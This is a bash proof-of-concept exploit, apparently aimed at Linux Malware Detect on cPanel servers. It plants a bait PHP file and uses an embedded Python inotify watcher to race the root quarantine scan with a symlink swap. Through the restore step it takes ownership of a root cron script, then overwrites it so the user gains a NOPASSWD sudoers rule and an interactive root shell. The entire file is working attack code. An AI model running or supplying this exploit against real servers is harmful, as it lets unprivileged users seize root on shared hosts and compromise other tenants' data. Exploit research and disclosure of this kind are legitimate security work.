#!/bin/bash
#
# ./maldet_lpe.sh [target-root-cron-script]
#
set -u
ME=$(id -un); MU=$(id -u)
[ "$MU" -ne 0 ] || { echo "[!] run as a normal cPanel user, not root"; exit 1; }
TARGET="${1:-/usr/sbin/kill_php_script}"
INSP=/usr/local/maldetect
H=$(getent passwd "$MU" 2>/dev/null | cut -d: -f6); { [ -n "$H" ] && [ -d "$H" ]; } || H="$HOME"

[ -e "$INSP/maldet" ] || echo "[*] note: $INSP not visible here (ok under CageFS; the root scan still sees it)."
if [ ! -f "$TARGET" ]; then
  echo "[!] TARGET '$TARGET' is not a regular file here. Under CageFS use a bind-mounted"
  echo "    /opt target + the SSH route (maldet_caged_lpe.sh). This script is non-caged."
  exit 1
fi
if [ -r "$INSP/conf.maldet" ]; then
  qh=$(grep -E '^quarantine_hits=' "$INSP/conf.maldet" | cut -d'"' -f2)
  [ "$qh" = 1 ] || echo "[*] note: quarantine_hits=$qh (needs 1; cPanel/Imunify set it)"
fi

SDIR="$H/public_html"; [ -d "$SDIR" ] && [ -w "$SDIR" ] || SDIR="$H"
BAIT="$SDIR/.lmd_$$.php"
N1ZB_HEX='3c3f70687020244f30304f4f303d276e317a62'
WATCH="$H/.lmdwatch.$$.py"
BK="$H/.lmd_tgt.$$.bak"
cp -f "$TARGET" "$BK" 2>/dev/null
cat > "$WATCH" <<'PY'
import os,sys,ctypes,struct,select,time
bait,target=sys.argv[1],sys.argv[2]
SETTLE=0.012
libc=ctypes.CDLL(None); fd=libc.inotify_init()
libc.inotify_add_watch(fd,os.path.dirname(bait).encode(),0x8|0x10|0x40|0x200)
name=os.path.basename(bait).encode()
closes=0; armed=False; t0=time.time()
def do_swap():
    try:
        os.unlink(bait); os.symlink(target,bait); open(bait+'.swapped','w').close()
    except Exception as e:
        sys.stderr.write('swap err %s\n'%e)
while time.time()-t0 < 3600:
    r,_,_=select.select([fd],[],[], SETTLE if armed else 5.0)
    if not r:
        if armed:                
            do_swap(); sys.exit(0)
        continue
    buf=os.read(fd,4096); i=0
    while i<len(buf):
        _wd,mask,_c,length=struct.unpack_from('iIII',buf,i); i+=16
        nm=buf[i:i+length].split(b'\x00',1)[0]; i+=length
        if nm!=name: continue
        if mask&(0x40|0x200):    
            sys.exit(0)
        if mask&(0x8|0x10):
            closes+=1
            if closes>=2: armed=True
PY

plant_bait() {
    { echo "$N1ZB_HEX" | xxd -r -p; head -c 220 /dev/zero | tr '\0' A; } > "$BAIT"
    chmod 0777 "$BAIT"
}

echo "[*] user=$ME uid=$MU   target=$TARGET ($(stat -c '%U:%G %a' "$TARGET" 2>/dev/null))"
echo "[*] bait=$BAIT"
plant_bait
rm -f "$BAIT.swapped"
python3 -I "$WATCH" "$BAIT" "$TARGET" 2>/dev/null &
WP=$!
echo "[*] race watcher armed (pid $WP, adaptive post-stat-gather swap)."
echo "[*] WAITING for a root maldet scan to quarantine the bait, then a restore."

owned=0; swapped=0; q_announced=0
for i in $(seq 1 720); do
    if [ -O "$TARGET" ] && [ -w "$TARGET" ]; then owned=1; break; fi
    [ -f "$BAIT.swapped" ] && swapped=1
    if [ "$q_announced" = 0 ] && { [ "$swapped" = 1 ] || [ "$(stat -c %a "$TARGET" 2>/dev/null)" = 0 ]; }; then
        echo "[+] bait swapped to a symlink and (being) quarantined; now waiting for the restore ..."
        q_announced=1
    fi
    sleep 5
done
kill "$WP" 2>/dev/null
if [ "$owned" != 1 ]; then
    echo "[!] did not gain ownership of $TARGET (no scan+restore, or race not won)."
    rm -f "$BAIT" "$BAIT.swapped" "$WATCH" 2>/dev/null
    exit 1
fi
echo "[+] we now OWN $TARGET -> $(stat -c '%U:%G %a' "$TARGET")"

echo "[*] planting payload into $TARGET (original already backed up at arm time) ..."
{ echo '#!/bin/bash'
  echo "echo '$ME ALL=(ALL) NOPASSWD: ALL' > /etc/sudoers.d/zz_lmd_poc; chown root:root /etc/sudoers.d/zz_lmd_poc; chmod 440 /etc/sudoers.d/zz_lmd_poc"
} > "$TARGET"

echo "[*] waiting for the root cron to run $TARGET (<=5 min) ..."
for i in $(seq 1 75); do sudo -n true 2>/dev/null && break; sleep 5; done

if sudo -n true 2>/dev/null; then
    echo "[+] ================= ROOT ================="
    sudo -n id
    if [ -t 0 ] && [ -t 1 ]; then
        echo "[+] dropping you into an interactive root shell (exit to auto-clean) ..."
        sudo -n -i
    fi
    echo "[+] ========================================"
else
    echo "[!] cron has not fired yet; once it does:  sudo -n -i"
fi

echo "[*] cleanup (restore TARGET + drop rule) ..."
cat "$BK" > "$TARGET" 2>/dev/null
sudo -n chown root:root "$TARGET" 2>/dev/null
sudo -n chmod 755 "$TARGET" 2>/dev/null
sudo -n rm -f /etc/sudoers.d/zz_lmd_poc 2>/dev/null
rm -f "$BAIT" "$BAIT.swapped" "$WATCH" "$BK" 2>/dev/null
echo "[*] done. $TARGET -> $(stat -c '%U:%G %a' "$TARGET")"
